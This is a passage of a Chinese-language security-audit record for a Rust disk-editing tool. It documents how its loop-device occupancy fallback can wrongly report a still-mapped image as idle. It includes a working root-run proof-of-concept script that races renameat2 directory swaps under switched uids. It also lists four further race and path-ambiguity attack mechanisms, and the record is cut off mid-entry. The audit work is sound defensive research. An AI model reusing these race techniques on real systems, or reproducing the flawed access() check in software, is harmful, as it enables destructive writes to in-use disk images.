{"id":"C-001","statement":"意图（推断）：本提交想把 loop 占用回退收窄为——仅当 loop 节点本身打不开时才读 sysfs `backing_file`：可证未绑定则跳过，解析出的句柄身份等于目标则按绑定处理，只有句柄身份不等于目标且祖先链被证明 `NonReplaceable` 才排除该 loop；节点可打开时的非 `ENXIO` ioctl 状态失败仍直接 `Unknown`、不查 sysfs。依据：实际 diff 中 `LoopBackingError::Status` 分支未变（occupancy.rs:696-704），只有 `NodeUnopenable` 分支新增 `observe_backing` + `classify_unopenable_loop_backing`（705-725 行），与提交说明一致。作者未在提交中给出凭据配置或跨挂载命名空间威胁模型决策记录，这是本边界的解释缺口。","falsifier":"若 `NodeUnopenable` 分支实际在非回退路径也被调用，或代码对 `LoopFallback::Identity` 不同身份不执行跳过而是返回 `Unknown`，则上述回退边界描述不成立。"}
```
### 第 44 条 · claim.revise · claim · C-002
- 更正理由：将独立证伪路对 C-002 的加强复现按 testimony 二手证据类型如实补记，不改动原有一手证据与分带锚点
- 当时完整旧值：
```json
{"id":"C-002","evidence":[{"type":"read","path":"src/platform/linux/occupancy.rs","line":549,"quote":"fn path_chain_manipulability(p: &std::path::Path) -> PathReplaceability {\n    let euid = unsafe { libc::geteuid() } as u32;\n    let mut chain = PathReplaceability::NonReplaceable;\n    for dir in p.ancestors().skip(1) {\n        if dir.as_os_str().is_empty() {\n            continue;\n        }\n        let Ok(meta) = std::fs::metadata(dir) else {\n            return PathReplaceability::Unknown;\n        };\n        if !meta.is_dir() {\n            return PathReplaceability::Unknown;\n        }\n        let Ok(c_dir) = CString::new(dir.as_os_str().as_bytes()) else {\n            return PathReplaceability::Unknown;\n        };\n        let access = if unsafe { libc::access(c_dir.as_ptr(), libc::W_OK) } == 0 {\n            AncestorAccess::Writable\n        } else {\n            match io::Error::last_os_error().raw_os_error() {\n                Some(libc::EACCES) | Some(libc::EROFS) | Some(libc::EPERM) => {\n                    AncestorAccess::NotWritable\n                }\n                _ => AncestorAccess::Error,\n            }\n        };\n        chain = merge_ancestor_manipulability(\n            chain,\n            directory_entry_manipulable(euid, meta.uid(), access),\n        );\n        if chain != PathReplaceability::NonReplaceable {\n            return chain;\n        }\n    }\n    chain\n}","end_line":584},{"type":"read","path":"src/platform/linux/occupancy.rs","line":565,"quote":"        let access = if unsafe { libc::access(c_dir.as_ptr(), libc::W_OK) } == 0 {"},{"type":"read","path":"src/platform/linux/occupancy.rs","line":577,"quote":"            directory_entry_manipulable(euid, meta.uid(), access),"},{"type":"read","path":"crates/core/src/policy/loop_backing.rs","line":54,"quote":"pub fn directory_entry_manipulable(\n    euid: u32,\n    dir_uid: u32,\n    access: AncestorAccess,\n) -> Option<bool> {\n    if euid == 0 || dir_uid == euid {\n        return Some(true);\n    }\n    match access {\n        AncestorAccess::Writable => Some(true),\n        AncestorAccess::NotWritable => Some(false),\n        AncestorAccess::Error => None,\n    }\n}","end_line":67},{"type":"read","path":"src/platform/linux/occupancy.rs","line":705,"quote":"            Err(LoopBackingError::NodeUnopenable(error)) => {\n                let obs = observe_backing(&name);\n                match classify_unopenable_loop_backing(&obs, target_identity) {\n                    LoopFallback::Unbound => continue,\n                    LoopFallback::Identity(dev, ino) => {\n                        if !same_file_identity(target_identity, (dev, ino)) {\n                            continue;\n                        }\n                    }\n                    LoopFallback::Unknown(reason) => {\n                        return Ok(Occupancy::Unknown {\n                            why: format!(\n                                \"loop {name} cannot be opened ({error}) and occupancy of {} \\\n                                 cannot be ruled out: {}\",\n                                path.display(),\n                                reason.phrase()\n                            ),\n                        });\n                    }\n                }","end_line":724},{"type":"read","path":"src/app/decide/admission/usage.rs","line":33,"quote":"    pub(crate) fn of(occupancy: &Occupancy) -> Self {\n        match occupancy {\n            Occupancy::Idle => Self::Idle,\n            Occupancy::Used { evidence }\n            | Occupancy::Mounted { evidence }\n            | Occupancy::UsedByDeviceMapper { evidence } => Self::Occupied(evidence.clone()),\n            Occupancy::MultiDeviceBtrfsMember { evidence } => {\n                Self::MultiDeviceMember(evidence.clone())\n            }\n            Occupancy::Unknown { why } => Self::Unknown(why.clone()),\n        }\n    }\n\n    /// 只有明确空闲才放行。\n    pub(crate) fn admits(&self) -> bool {\n        matches!(self, Self::Idle)\n    }","end_line":49},{"type":"read","path":"src/app/decide/admission/usage.rs","line":191,"quote":"pub(crate) fn admit_whole_occupancy(what: &str, occupancy: &Occupancy) -> Option<UsageBlock> {\n    match UsageReading::of(occupancy) {\n        UsageReading::Idle => None,\n        UsageReading::Occupied(evidence) => Some(UsageBlock::Occupied(evidence)),\n        UsageReading::MultiDeviceMember(evidence) => Some(UsageBlock::MultiDeviceMember {\n            what: what.to_owned(),\n            evidence,\n        }),\n        UsageReading::Unknown(why) => Some(UsageBlock::Unknown(why)),\n    }","end_line":200},{"type":"primary","edition":"Linux v6.12 上游源码（torvalds/linux fs/open.c，本地下载核对）","location":"fs/open.c:377-437","quote":" * access() needs to use the real uid/gid, not the effective uid/gid.\n * We do this by temporarily clearing all FS-related capabilities and\n * switching the fsuid/fsgid around to the real ones.\n *\n * Creating new credentials is expensive, so we try to skip doing it,\n * which we can if the result would match what we already got.\n */\nstatic bool access_need_override_creds(int flags)\n{\n\tconst struct cred *cred;\n\n\tif (flags & AT_EACCESS)\n\t\treturn false;\n\n\tcred = current_cred();\n\tif (!uid_eq(cred->fsuid, cred->uid) ||\n\t    !gid_eq(cred->fsgid, cred->gid))\n\t\treturn true;\n\n\tif (!issecure(SECURE_NO_SETUID_FIXUP)) {\n\t\tkuid_t root_uid = make_kuid(cred->user_ns, 0);\n\t\tif (!uid_eq(cred->uid, root_uid)) {\n\t\t\tif (!cap_isclear(cred->cap_effective))\n\t\t\t\treturn true;\n\t\t} else {\n\t\t\tif (!cap_isidentical(cred->cap_effective,\n\t\t\t    cred->cap_permitted))\n\t\t\t\treturn true;\n\t\t}\n\t}\n\n\treturn false;\n}\n\nstatic const struct cred *access_override_creds(void)\n{\n\tconst struct cred *old_cred;\n\tstruct cred *override_cred;\n\n\toverride_cred = prepare_creds();\n\tif (!override_cred)\n\t\treturn NULL;\n\n\t/*\n\t * XXX access_need_override_creds performs checks in hopes of skipping\n\t * this work. Make sure it stays in sync if making any changes in this\n\t * routine.\n\t */\n\n\toverride_cred->fsuid = override_cred->uid;\n\toverride_cred->fsgid = override_cred->gid;\n\n\tif (!issecure(SECURE_NO_SETUID_FIXUP)) {\n\t\t/* Clear the capabilities if we switch to a non-root user */\n\t\tkuid_t root_uid = make_kuid(override_cred->user_ns, 0);\n\t\tif (!uid_eq(override_cred->uid, root_uid))\n\t\t\tcap_clear(override_cred->cap_effective);\n\t\telse\n\t\t\toverride_cred->cap_effective =\n\t\t\t\toverride_cred->cap_permitted;\n\t}"},{"type":"run","command":"/tmp/diskedit-audit-scaffold/run_race_repro.sh /workspace","exit":0,"summary":"完整未筛选汇总行：SUMMARY vuln_idle=27249 vuln_unknown=175445 vuln_used=164360 fixed_idle=0 fixed_unknown=34824 fixed_used=265883。两段测试进程均 exit 0，脚本 exit 0；漏洞段 stderr 为 child euid=2001 access_W_OK_ret=-1 chain=NonReplaceable，对照段为 access_W_OK_ret=-1 chain=Replaceable。脚本用 mktemp 目录复制源码、独立 target 目录，跑完自删临时副本与 /opt 测试目录；脚本全文快照附于同批 repro.files。"},{"type":"repro","steps":"在 Linux root 环境（需 /opt 可写且 /opt、/ 目录链非当前非 root euid 可写，已在本机 root 验证）执行以下自包含命令；脚本内嵌完整 Rust 测试模块，自动复制对象源到一次性 mktemp 目录、先跑未改代码、再用 Python 断言唯一匹配后把 `libc::access` 替换为 `faccessat(AT_FDCWD,...,AT_EACCESS)` 跑对照，最后核对漏洞版 idle>0 且对照版 idle==0，退出码非 0 则整体失败并清理临时目录：\n\nbash run_race_repro.sh /workspace\n\n核心构造（完整实现见 files 快照）：\n- d 目录 chown 4000:3000、chmod 0070，父链 base 0755、/opt 0755、/ 0755 归 root。\n- T=img、Q=other 各 1MiB（全零/0x55）mode 0644；预先 File::open(d/img) 持有 T 句柄，`read_link(/proc/self/fd/<fd>)` 每次动态取内核 `d_path` 当前路径后调用真实 `observe_backing_path_identity`（与 `observe_sysfs_backing` 在 trim 后调用同一函数）。\n- 攻击者子进程 setgroups(0)、setresgid(3000,3000,3000)、setresuid(2000,2000,2000)，循环 SYS_renameat2(RENAME_EXCHANGE)。\n- DiskEdit 子进程 setgroups(0)、setresgid(2001,3000,3000)、setresuid(2001,2001,2001)，调用真实 `image_occupancy_source`（read_loop_identity 接缝返回 NodeUnopenable(PermissionDenied)）。","result":"本机从 /workspace 完整重放退出码 0：vuln 段 8s 得 idle=27249 unknown=175445 used=164360 other=0，backing_handle_still 句柄身份不变（同一次运行示例为 (50,2145528)）；fixed 段 8s 得 idle=0 unknown=34824 used=265883 other=0；输出 SUMMARY vuln_idle=27249 vuln_unknown=175445 vuln_used=164360 fixed_idle=0 fixed_unknown=34824 fixed_used=265883。此前独立一次 8s 运行也得 idle=20082 vs 修复后 idle=0。","expected":"未改代码：在 `access(W_OK)=EACCES` 且 `chain=NonReplaceable` 的条件下，目标 T 仍被打开的 backing 句柄持有时出现 `Occupancy::Idle`（idle>0）。修复后（有效凭证 AT_EACCESS 判定）：同一攻击与目录布局下 `chain=Replaceable`，不匹配身份一律 Unknown、匹配身份 Used，`idle==0`。","files":[{"path":"run_race_repro.sh","content":"#!/usr/bin/env bash\n# Self-contained replay for the unopenable-loop NonReplaceable credential mismatch.\n# Requires: Linux root (chown/setresuid/setgroups), /opt writable on a non-world-writable dir chain, rustc/cargo and C toolchain.\nset -u\nSRC_ROOT=\"${1:-/workspace}\"\nWORK=\"$(mktemp -d /tmp/diskedit-race-verify.XXXXXX)\"\ncleanup() {\n  # The Rust parent test removes its own /opt/diskedit-race-repro-<child-pid> directory; remove only our own mktemp dir here.\n  rm -rf \"$WORK\"\n}\ntrap cleanup EXIT\n\nmkdir -p \"$WORK/src\"\ntar -C \"$SRC_ROOT\" --exclude='./.git' --exclude='./target' --exclude='./Cargo.lock' --exclude='./tmp' -cf - . | tar -C \"$WORK/src\" -xf - || exit 90\nif [ -f \"$SRC_ROOT/Cargo.lock\" ]; then\n  cp \"$SRC_ROOT/Cargo.lock\" \"$WORK/src/Cargo.lock\"\nfi\ncat >> \"$WORK/src/src/platform/linux/occupancy.rs\" <<'RS_EOF'\n\n\n#[cfg(test)]\nmod credential_race_repro {\n    use super::*;\n    use std::ffi::CString;\n    use std::os::unix::ffi::OsStrExt;\n    use std::time::{Duration, Instant};\n\n    #[test]\n    fn real_credential_mismatch_can_turn_bound_target_into_idle() {\n        if std::env::var_os(\"DISKEDIT_REPRO_RACE_CHILD\").is_some() {\n            run_child();\n            return;\n        }\n        let base = format!(\"/opt/diskedit-race-repro-{}\", std::process::id());\n        let _ = std::fs::remove_dir_all(&base);\n        std::fs::create_dir_all(&base).unwrap();\n        std::fs::set_permissions(&base, std::os::unix::fs::PermissionsExt::from_mode(0o755)).unwrap();\n        let d = Path::new(&base).join(\"d\");\n        std::fs::create_dir(&d).unwrap();\n        let cd = CString::new(d.as_os_str().as_bytes()).unwrap();\n        assert_eq!(unsafe { libc::chown(cd.as_ptr(), 4000, 3000) }, 0);\n        assert_eq!(unsafe { libc::chmod(cd.as_ptr(), 0o070) }, 0);\n        let p_img = d.join(\"img\");\n        let p_other = d.join(\"other\");\n        for (p, byte) in [(&p_img, 0u8), (&p_other, 0x55u8)] {\n            let mut f = std::fs::OpenOptions::new().create(true).write(true).truncate(true).open(p).unwrap();\n            let buf = vec![byte; 1024 * 1024];\n            std::io::Write::write_all(&mut f, &buf).unwrap();\n            f.set_permissions(std::os::unix::fs::PermissionsExt::from_mode(0o644)).unwrap();\n            let cp = CString::new(p.as_os_str().as_bytes()).unwrap();\n            assert_eq!(unsafe { libc::chown(cp.as_ptr(), 2001, 4000) }, 0);\n            assert_eq!(unsafe { libc::chmod(cp.as_ptr(), 0o644) }, 0);\n        }\n        let tmeta = std::fs::metadata(&p_img).unwrap();\n        let sysfs = Path::new(&base).join(\"sys\");\n        std::fs::create_dir_all(sysfs.join(\"block/loop9/loop\")).unwrap();\n        std::fs::write(sysfs.join(\"block/loop9/loop/backing_file\"), format!(\"{}\\n\", p_img.display())).unwrap();\n        let swaps = Path::new(&base).join(\"swaps\");\n        std::fs::write(&swaps, b\"Filename Type Size Used Priority\\n\").unwrap();\n\n        let out = std::process::Command::new(std::env::current_exe().unwrap())\n            .arg(\"--exact\")\n            .arg(\"platform::linux::occupancy::credential_race_repro::real_credential_mismatch_can_turn_bound_target_into_idle\")\n            .arg(\"--test-threads=1\")\n            .arg(\"--nocapture\")\n            .env(\"DISKEDIT_REPRO_RACE_CHILD\", \"1\")\n            .env(\"REPRO_BASE\", &base)\n            .env(\"REPRO_T_DEV\", tmeta.dev().to_string())\n            .env(\"REPRO_T_INO\", tmeta.ino().to_string())\n            .output()\n            .unwrap();\n        let _ = std::fs::remove_dir_all(&base);\n        println!(\"CHILD STDOUT:\\n{}\", String::from_utf8_lossy(&out.stdout));\n        println!(\"CHILD STDERR:\\n{}\", String::from_utf8_lossy(&out.stderr));\n        assert!(out.status.success(), \"child failed: {}\", out.status);\n    }\n\n    fn run_child() {\n        let base = std::path::PathBuf::from(std::env::var(\"REPRO_BASE\").unwrap());\n        let t_dev: u64 = std::env::var(\"REPRO_T_DEV\").unwrap().parse().unwrap();\n        let t_ino: u64 = std::env::var(\"REPRO_T_INO\").unwrap().parse().unwrap();\n        let d = base.join(\"d\");\n        let cd = CString::new(d.as_os_str().as_bytes()).unwrap();\n        let c_img = CString::new(\"img\").unwrap();\n        let c_other = CString::new(\"other\").unwrap();\n\n        // Hold T open like a loop backing file: fd metadata identity stays T across renames.\n        let backing_handle = File::open(d.join(\"img\")).unwrap();\n        assert_eq!(backing_handle.metadata().unwrap().ino(), t_ino);\n        let fd_link = format!(\"/proc/self/fd/{}\", backing_handle.as_raw_fd());\n        // Verify procfs magic symlink resolves via kernel d_path to current T path before any rename.\n        assert_eq!(std::fs::read_link(&fd_link).unwrap(), d.join(\"img\"));\n\n        let dirfd = unsafe { libc::open(cd.as_ptr(), libc::O_RDONLY | libc::O_DIRECTORY) };\n        assert!(dirfd >= 0);\n        let mut deadline_ts = libc::timespec { tv_sec: 0, tv_nsec: 0 };\n        unsafe { libc::clock_gettime(libc::CLOCK_MONOTONIC, &mut deadline_ts) };\n        deadline_ts.tv_sec += 8;\n\n        unsafe {\n            let pid = libc::fork();\n            assert!(pid >= 0);\n            if pid == 0 {\n                if libc::setgroups(0, std::ptr::null()) != 0\n                    || libc::setresgid(3000, 3000, 3000) != 0\n                    || libc::setresuid(2000, 2000, 2000) != 0\n                {\n                    libc::_exit(10);\n                }\n                let mut now = deadline_ts;\n                loop {\n                    libc::syscall(\n                        libc::SYS_renameat2,\n                        dirfd,\n                        c_img.as_ptr(),\n                        dirfd,\n                        c_other.as_ptr(),\n                        libc::RENAME_EXCHANGE,\n                    );\n                    libc::clock_gettime(libc::CLOCK_MONOTONIC, &mut now);\n                    if now.tv_sec > deadline_ts.tv_sec\n                        || (now.tv_sec == deadline_ts.tv_sec && now.tv_nsec >= deadline_ts.tv_nsec)\n                    {\n                        break;\n                    }\n                }\n                libc::_exit(0);\n            }\n\n            assert_eq!(libc::close(dirfd), 0);\n            assert_eq!(libc::setgroups(0, std::ptr::null()), 0);\n            assert_eq!(libc::setresgid(2001, 3000, 3000), 0);\n            assert_eq!(libc::setresuid(2001, 2001, 2001), 0);\n            assert_eq!(libc::geteuid(), 2001);\n            let acc = libc::access(cd.as_ptr(), libc::W_OK);\n            let chain = path_chain_manipulability(&d.join(\"img\"));\n            eprintln!(\"child euid={} access_W_OK_ret={} chain={chain:?}\", libc::geteuid(), acc);\n\n            let sysfs = base.join(\"sys\");\n            let swaps = base.join(\"swaps\");\n            let label = d.join(\"img\");\n            let mut counts = (0usize, 0usize, 0usize, 0usize); // idle, unknown, used, other\n            let start = Instant::now();\n            let run_for = Duration::from_secs(8);\n            while start.elapsed() < run_for {\n                let occ = image_occupancy_source(\n                    &sysfs,\n                    &swaps,\n                    OccupancySource::Path(&label),\n                    (t_dev, t_ino),\n                    false,\n                    |_| {\n                        Err(LoopBackingError::NodeUnopenable(io::Error::new(\n                            io::ErrorKind::PermissionDenied,\n                            \"unopenable loop node\",\n                        )))\n                    },\n                    |_| {\n                        // Kernel loop_attr_backing_file_show calls file_path(lo->lo_backing_file)\n                        // which is d_path on the open backing file. Reading /proc/self/fd/<fd>\n                        // invokes the same d_path on the same open handle at this instant.\n                        let current_path = std::fs::read_link(&fd_link).unwrap();\n                        observe_backing_path_identity(&current_path)\n                    },\n                )\n                .unwrap();\n                match occ {\n                    Occupancy::Idle => counts.0 += 1,\n                    Occupancy::Unknown { .. } => counts.1 += 1,\n                    Occupancy::Used { .. } => counts.2 += 1,\n                    _ => counts.3 += 1,\n                }\n            }\n            libc::kill(pid, libc::SIGKILL);\n            libc::waitpid(pid, std::ptr::null_mut(), 0);\n            let final_t_dev = backing_handle.metadata().unwrap().dev();\n            let final_t_ino = backing_handle.metadata().unwrap().ino();\n            println!(\n                \"REPRO_RESULT idle={} unknown={} used={} other={} backing_handle_still=({}, {}) elapsed_ms={}\",\n                counts.0, counts.1, counts.2, counts.3, final_t_dev, final_t_ino, start.elapsed().as_millis()\n            );\n        }\n    }\n}\n\nRS_EOF\n\nexport CARGO_TARGET_DIR=\"$WORK/target\"\ncd \"$WORK/src\" || exit 91\ncargo test --lib credential_race_repro -- --nocapture > \"$WORK/vuln.log\" 2>&1\nrc1=$?\ncat \"$WORK/vuln.log\"\nif [ \"$rc1\" -ne 0 ]; then\n  echo \"VULN_RUN_FAILED exit=$rc1\"\n  exit 92\nfi\n\npython3 - \"$WORK/src/src/platform/linux/occupancy.rs\" <<'PYEOF' || exit 93\nfrom pathlib import Path\nimport sys\np = Path(sys.argv[1])\ns = p.read_text()\nold = 'libc::access(c_dir.as_ptr(), libc::W_OK)'\nnew = 'libc::faccessat(libc::AT_FDCWD, c_dir.as_ptr(), libc::W_OK, libc::AT_EACCESS)'\nassert s.count(old) == 1, s.count(old)\np.write_text(s.replace(old, new))\nPYEOF\n\ncargo test --lib credential_race_repro -- --nocapture > \"$WORK/fixed.log\" 2>&1\nrc2=$?\ncat \"$WORK/fixed.log\"\nif [ \"$rc2\" -ne 0 ]; then\n  echo \"FIXED_RUN_FAILED exit=$rc2\"\n  exit 94\nfi\n\npython3 - \"$WORK/vuln.log\" \"$WORK/fixed.log\" <<'PYEOF'\nimport re, sys\nfrom pathlib import Path\nv = Path(sys.argv[1]).read_text()\nf = Path(sys.argv[2]).read_text()\nvm = re.search(r'REPRO_RESULT idle=(\\d+) unknown=(\\d+) used=(\\d+) other=(\\d+)', v)\nfm = re.search(r'REPRO_RESULT idle=(\\d+) unknown=(\\d+) used=(\\d+) other=(\\d+)', f)\nassert vm and fm, (vm, fm)\nvi = int(vm.group(1)); fi = int(fm.group(1))\nprint(f'SUMMARY vuln_idle={vi} vuln_unknown={vm.group(2)} vuln_used={vm.group(3)} fixed_idle={fi} fixed_unknown={fm.group(2)} fixed_used={fm.group(3)}')\nassert vi > 0, 'expected false Idle before fix'\nassert fi == 0, 'expected zero false Idle after AT_EACCESS fix'\nPYEOF\nexit $?\n"}]}]}
```
### 第 45 条 · claim.revise · claim · C-007
- 更正理由：按独立复核指出的 Stage 0 先断言 obs 导致 occ 未求值问题，主审重排脚本亲自重跑实测 Idle 后更新证据与陈述，并把跨命名空间内核侧补测明确标为二手 testimony
- 当时完整旧值：
```json
{"id":"C-007","statement":"事实 → 影响：\n事实：本提交在 loop 节点打不开时把非空 sysfs `backing_file` 交给 `observe_backing_path_identity`，以 `O_NOFOLLOW|O_NONBLOCK` 打开字符串路径、`fstat` 取身份、检查 `path_chain_manipulability` 后再 `lstat` 与句柄比对（occupancy.rs:492-542），并在 `classify_unopenable_loop_backing` 中只要 `replaceable == NonReplaceable` 就把解析出的 `(dev,ino)` 当作可排除 loop 的 `Identity`（loop_backing.rs:118-119），最终对 `Identity(D) != target(T)` 在 occupancy.rs:709-712 `continue` 跳过 loop。内核侧 `loop/backing_file` 并不是绑定时冻结的内核 inode 凭据：它在每次读取时由 `loop_attr_backing_file_show` 在 `lo_lock` 内对 `lo->lo_backing_file` 调 `file_path` 并把结果原样复制后追加一个 `'\\n'`（linux-loop.c:685-704），`file_path` 调的是 `d_path`（linux-open.c:1072-1075）。因此下面的身份错配均落在本次新增的跳过通道里，而基线对非空 `backing_file` 一律 `Unknown`（本次新引入）。\n\n四个独立机制（主审均在干净源码副本、真实生产 `observe_sysfs_backing`/`observe_backing_path_identity`/`image_occupancy_source` 上复跑，测试断言改为安全属性 `非 Idle`）：\n- M1 尾部换行多剥（用户态从真实 `observe_sysfs_backing` 起已实测，euid=1000 普通 uid/gid，无 C-002 凭据问题，`NonReplaceable` 字面值真）：loop 实际绑定文件 `img\\n`（inode T），内核 `file_path` 输出含文件名末尾换行的 `/.../img\\n` 再追加一个换行，原始文本为 `.../img\\n\\n`；第 502 行 `trim_end_matches('\\n')` 全部剥掉变成 `/.../img`。同目录 root 0755 链下存在不同 inode 普通文件 `img`（D），open/fstat/lstat 与 NonReplaceable 全部自洽落到 D，跳过 loop 后非 btrfs 目标返回 `Idle`。安全断言在 Stage 0 退出码 101 RED；仅改 `strip_suffix('\\n')` 后恢复真实 `img\\n` 路径，返回 `Used`（Stage 1 GREEN）。文件名末尾换行是内核未转义的原始文件名字节（loop.c:698-701 + d_path 原样拼名）。\n- M2 ` (deleted)` 字面歧义（已实测，含本机 5.15.120 内核 `d_path` 输出实证）：内核 `d_path.c:255-256` 注释明确写 `\" (deleted)\"` 后缀 `Note that this is ambiguous`，287-288 行对 `d_unlinked` dentry 拼 11 字节字面后缀。loop 绑定后原目录项 `foo` 被 unlink，但 inode T 经另一硬链接 `alias` 或已打开句柄仍是目标且仍被 loop 绑定；若同目录（对读者 euid=1000 不可操纵）存在字面文件名为 `foo (deleted)` 的普通文件 D，`backing_file` 文本 `/dir/foo (deleted)\\n` 被原样当路径重开，打开的是 D 而不是 T，Path 与 `File(handle)`（对应句柄复核来源）两种 source 均实测返回 `Idle`；本机 5.15.120 打开普通文件 unlink 后 `readlink(/proc/self/fd/<fd>)` 实测返回精确后缀 ` (deleted)`，且对 `readlink` 返回路径做 `symlink_metadata` 得到的是字面诱饵文件 inode 而非 fd inode。剥掉 ` (deleted)` 再重开也不安全（原位置可能已重建新 inode）。\n- M3 `d_path` 路径字符串与读者命名空间/挂载栈差异（内核半段为 v6.12 一手源码静态推导，未在本机动态读 loop sysfs 原始字节；用户态路径解析半段已实测 Idle）：`d_path` 用读者 `current->fs->root`（d_path.c:286）做终点，`__prepend_path` 到达外部 mount namespace 根返回 1（123 行）、到达 detached/匿名挂载返回 2（125 行）；`prepend_path` 只对 `error==3` 清空缓冲（189-190 行）而 `d_path` 在第 291 行**忽略返回值**（区别于 `__d_path` 在 222 行检查 `>0` 返回 NULL），于是跨命名空间根/chroot/`MNT_DETACH` 可能输出保留的部分绝对路径。同命名空间下，`__prepend_path` 沿文件自身 `f_path.mnt` 的 `mnt_parent`/`mnt_mountpoint` 回溯（110-118 行），对后来叠在同一挂载点上方的覆盖挂载无感知，字符串仍是被覆盖路径；而用户态 `open`/`metadata`/`access`/`symlink_metadata` 全部穿透栈顶覆盖挂载落到覆盖层 D。`O_NOFOLLOW` 与 `is_symlink()` 也只挡末段符号链接（519、531-534），中间目录 symlink 在用户态半段实测可穿透并返回 `IdentityResolved(... NonReplaceable)` 与 `Idle`。给定“内核字符串指向读者命名空间 D”时，`image_occupancy_source` 用户态半段（纯外来路径与中间 symlink 两例）实测为 `Idle`，在 Stage 0 安全断言均 RED。\n- M4 第三方目录属主在检查内部窗口换名（确定性无概率栅栏复现）：`NonReplaceable` 只证明**当前 euid** 对目录不可写（550、575-578），不能阻止目录的属主（另一个普通非 root 用户）在 `read_to_string`（493）与 `opts.open`（520）之间改目录项。主审用两个 FIFO 同步两个独立进程：目录 `d` 属主 uid=500、mode 0755，DiskEdit 子进程普通 uid/euid=1000、gid=1000、无能力，`access(W_OK)` 实测 -1 且 `path_chain_manipulability` 确为 `NonReplaceable`；无交换对照调用真实 `observe_sysfs_backing` 返回 `Used`；另一个独立 uid=500 属主进程在读完 `backing_file` 文本后收到信号执行一次 `renameat2(RENAME_EXCHANGE)`，DiskEdit 随后执行真实 trim 与 `observe_backing_path_identity`，结果 `image_occupancy_source` 返回 **`Idle`**（安全断言 RED，exit 101）。同一循环仍绑定原 inode T 从未解绑。仅加 `AT_EACCESS` 后仍 `Idle`（证明与 C-002 的 access 凭据错配独立）；仅取消非目标回退身份跳过（恢复原版 `access`）后变为 `Unknown` 且对照仍 `Used`（GREEN，exit 0）。\n\n影响：以上每条中 loop 都在检查前已绑定 T、检查全程和返回后仍绑定 T；一旦其它 loop 也未占用且 swap/btrfs 无占用证据，occupancy.rs:791 落到 833 返回 `Occupancy::Idle`。`UsageReading` 与 `admit_whole_occupancy` 对 `Idle` 放行，`verify_occupancy` 在快照同为 `Idle` 时通过，使对仍被 loop 映射的镜像执行写表、移动/收缩或 mkfs 破坏成为可能（内核与外部消费者仍在按旧视图读写同一 inode，可能超出恢复记录 pre-image 可撤销范围）。不可逆：会。这违反的是检查时点对既有绑定的事实判定，不是文档豁免的“检查后新创建 loop”。各子机制前提不同：M1 需文件名末尾换行与前缀同名文件并存；M2 需原 dentry unlink 与字面 ` (deleted)` 文件并存；M3 需命名空间/根/覆盖挂载差异；M4 需第三方目录属主并发换名（其是否被并发边界整体豁免存在解释空间，但 M1、M2 无需任何并发即可触发）。已加载 adversarial 与 verification 册并做了放行/拒绝两侧与修复变异对照。","evidence":[{"type":"read","path":"src/platform/linux/occupancy.rs","line":493,"quote":"    let Ok(backing) = std::fs::read_to_string("},{"type":"read","path":"src/platform/linux/occupancy.rs","line":502,"quote":"    let trimmed = backing.trim_end_matches('\\n');"},{"type":"read","path":"src/platform/linux/occupancy.rs","line":534,"quote":"    if lstat_now.file_type().is_symlink() || lstat_now.dev() != dev || lstat_now.ino() != ino {"},{"type":"read","path":"src/platform/linux/occupancy.rs","line":513,"quote":"fn observe_backing_path_identity(p: &std::path::Path) -> UnopenableLoopBacking {\n    if !p.is_absolute() {\n        return UnopenableLoopBacking::IdentityUnresolved;\n    }\n    let mut opts = std::fs::OpenOptions::new();\n    opts.read(true)\n        .custom_flags(libc::O_NOFOLLOW | libc::O_CLOEXEC | libc::O_NONBLOCK);\n    let Ok(file) = opts.open(p) else {\n        return UnopenableLoopBacking::IdentityUnresolved;\n    };\n    let Ok(fd_meta) = file.metadata() else {\n        return UnopenableLoopBacking::IdentityUnresolved;\n    };\n    if !fd_meta.file_type().is_file() && fd_meta.mode() & libc::S_IFMT != libc::S_IFBLK {\n        return UnopenableLoopBacking::IdentityUnresolved;\n    }\n    let (dev, ino) = (fd_meta.dev(), fd_meta.ino());\n    let replaceable = path_chain_manipulability(p);\n    let Ok(lstat_now) = std::fs::symlink_metadata(p) else {\n        return UnopenableLoopBacking::IdentityUnresolved;\n    };\n    if lstat_now.file_type().is_symlink() || lstat_now.dev() != dev || lstat_now.ino() != ino {\n        return UnopenableLoopBacking::IdentityUnresolved;\n    }\n    UnopenableLoopBacking::IdentityResolved {\n        dev,\n        ino,\n        replaceable,\n    }\n}","end_line":542},{"type":"read","path":"src/platform/linux/occupancy.rs","line":705,"quote":"            Err(LoopBackingError::NodeUnopenable(error)) => {\n                let obs = observe_backing(&name);\n                match classify_unopenable_loop_backing(&obs, target_identity) {\n                    LoopFallback::Unbound => continue,\n                    LoopFallback::Identity(dev, ino) => {\n                        if !same_file_identity(target_identity, (dev, ino)) {\n                            continue;\n                        }\n                    }\n                    LoopFallback::Unknown(reason) => {\n                        return Ok(Occupancy::Unknown {\n                            why: format!(\n                                \"loop {name} cannot be opened ({error}) and occupancy of {} \\\n                                 cannot be ruled out: {}\",\n                                path.display(),\n                                reason.phrase()\n                            ),\n                        });\n                    }\n                }","end_line":724},{"type":"read","path":"src/platform/linux/occupancy.rs","line":791,"quote":"    btrfs_occupancy_from_source(source, 0, \"the image holds no loop binding\")"},{"type":"read","path":"src/platform/linux/occupancy.rs","line":833,"quote":"        BtrfsMembers::Single | BtrfsMembers::NotBtrfs => Ok(Occupancy::Idle),"},{"type":"read","path":"crates/core/src/policy/loop_backing.rs","line":113,"quote":"        UnopenableLoopBacking::IdentityResolved {\n            dev,\n            ino,\n            replaceable,\n        } => {\n            if (*dev, *ino) == target || *replaceable == PathReplaceability::NonReplaceable {\n                LoopFallback::Identity(*dev, *ino)\n            } else if *replaceable == PathReplaceability::Replaceable {\n                LoopFallback::Unknown(LoopUnknownReason::PathReplaceable)\n            } else {\n                LoopFallback::Unknown(LoopUnknownReason::ReplaceabilityUnknown)\n            }\n        }","end_line":125},{"type":"primary","edition":"Linux v6.12 上游源码 torvalds/linux（drivers/block/loop.c，本地快照 linux-loop.c）","location":"drivers/block/loop.c:685-704","quote":"static ssize_t loop_attr_backing_file_show(struct loop_device *lo, char *buf)\n{\n\tssize_t ret;\n\tchar *p = NULL;\n\n\tspin_lock_irq(&lo->lo_lock);\n\tif (lo->lo_backing_file)\n\t\tp = file_path(lo->lo_backing_file, buf, PAGE_SIZE - 1);\n\tspin_unlock_irq(&lo->lo_lock);\n\n\tif (IS_ERR_OR_NULL(p))\n\t\tret = PTR_ERR(p);\n\telse {\n\t\tret = strlen(p);\n\t\tmemmove(buf, p, ret);\n\t\tbuf[ret++] = '\\n';\n\t\tbuf[ret] = 0;\n\t}\n\n\treturn ret;"},{"type":"primary","edition":"Linux v6.12 上游源码 